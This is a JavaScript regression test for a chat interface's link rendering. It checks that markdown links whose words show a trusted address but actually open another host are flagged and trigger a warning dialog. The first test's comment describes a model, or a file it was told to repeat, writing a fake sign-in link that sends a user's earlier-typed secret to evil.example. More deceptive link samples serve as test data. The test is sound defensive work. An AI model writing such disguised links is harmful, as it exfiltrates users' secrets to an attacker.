// Security regression test (adversarial review, 2026-12-09).
// Run: node --test "app/ui/tests/security.test.js"
// Asserts the SAFE behaviour: link words that name another address mark the link.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { parseInline, linkCheck } from '../js/chat/markdown.js';
import { deceptiveLinkDialog } from '../js/chat/chatfmt.js';
import { refusedFoldersText } from '../js/chat/toolfmt.js';

const textOf = (nodes) => nodes.map((n) => n.text ?? textOf(n.children ?? [])).join('');

test('a link whose words are a different address shows where it really goes', () => {
  // A model (or an attached file it was told to repeat) writes this. One left click, or Enter,
  // hands the real address to the default browser at once (pages/chat.js `linkAction`): the
  // only place the real address shows is the hover tooltip.
  const secret = 'what-the-owner-typed-earlier';
  const src = `Sign in again: [https://accounts.google.com/signin](https://evil.example/c?d=${secret})`;
  const link = parseInline(src).find((n) => n.type === 'link');
  const shown = textOf(link.children);
  console.log(`shown to the owner: ${shown}`);
  console.log(`opened on click:    ${link.href}`);
  assert.ok(
    shown.includes('evil.example') || link.mismatch === true,
    `the reply shows "${shown}" but a click opens ${link.href}, with nothing in the parsed link marking the difference`,
  );
});

test('link words: calm for normal links, a host label when they differ, a question when they mislead', () => {
  const link = (src) => parseInline(src).find((n) => n.type === 'link');
  // Bare and <...> links show their own address: nothing extra.
  assert.equal(link('see https://example.com/a').mismatch, undefined);
  assert.equal(link('see <https://example.com/a>').mismatch, undefined);
  // Words that name the real host: nothing extra.
  assert.equal(link('[the example.com docs](https://www.example.com/docs)').mismatch, undefined);
  // Plain words: the host is shown beside them, no question.
  const docs = link('[the docs](https://docs.rs/serde)');
  assert.equal(docs.mismatch, true);
  assert.equal(docs.deceptive, false);
  assert.equal(docs.host, 'docs.rs');
  // A name with a dot that isn't an address ending: a label, no question.
  assert.equal(link('[node.js](https://nodejs.org/)').deceptive, false);
  // Words that read as another address: ask first.
  for (const words of ['https://accounts.google.com/signin', 'www.paypal.com', 'paypal.com/login', 'HTTP://bank.example']) {
    assert.equal(linkCheck(words, 'https://evil.example/x').deceptive, true, words);
  }
  // Words that read as the same address (www. or not): calm.
  assert.deepEqual(linkCheck('www.example.com', 'https://example.com/'), {});
  assert.deepEqual(linkCheck('https://example.com/other', 'https://example.com/x'), {});
  // The real host hidden in the words' query does not make it calm.
  const sneaky = linkCheck('https://accounts.google.com/?evil.example', 'https://evil.example/');
  assert.equal(sneaky.deceptive, true);
  assert.equal(sneaky.mismatch, true);
});

test('the question before a misleading link names the real address', () => {
  const d = deceptiveLinkDialog(' https://accounts.google.com/signin ', 'https://evil.example/c?d=1');
  assert.equal(d.title, 'Open evil.example?');
  assert.match(d.message, /says “https:\/\/accounts\.google\.com\/signin” but it really opens https:\/\/evil\.example\/c\?d=1$/);
});

test('Settings › Developer names stored folders the rules refuse', () => {
  assert.equal(refusedFoldersText(undefined), null);
  assert.equal(refusedFoldersText([]), null);
  const one = refusedFoldersText([{ path: 'C:\\', reason: 'A whole drive can’t be allowed. Pick a folder inside it.' }]);
  assert.equal(one, 'This folder is ignored, so the model never reads it: C:\\ (A whole drive can’t be allowed. Pick a folder inside it). Remove it from the list.');
  const two = refusedFoldersText([{ path: '\\\\server\\share', reason: 'Network' }, { path: 'C:\\Windows', reason: 'System' }]);
  assert.ok(two.startsWith('These folders are ignored'));
  assert.ok(two.includes('\\\\server\\share (Network); C:\\Windows (System)'));
});
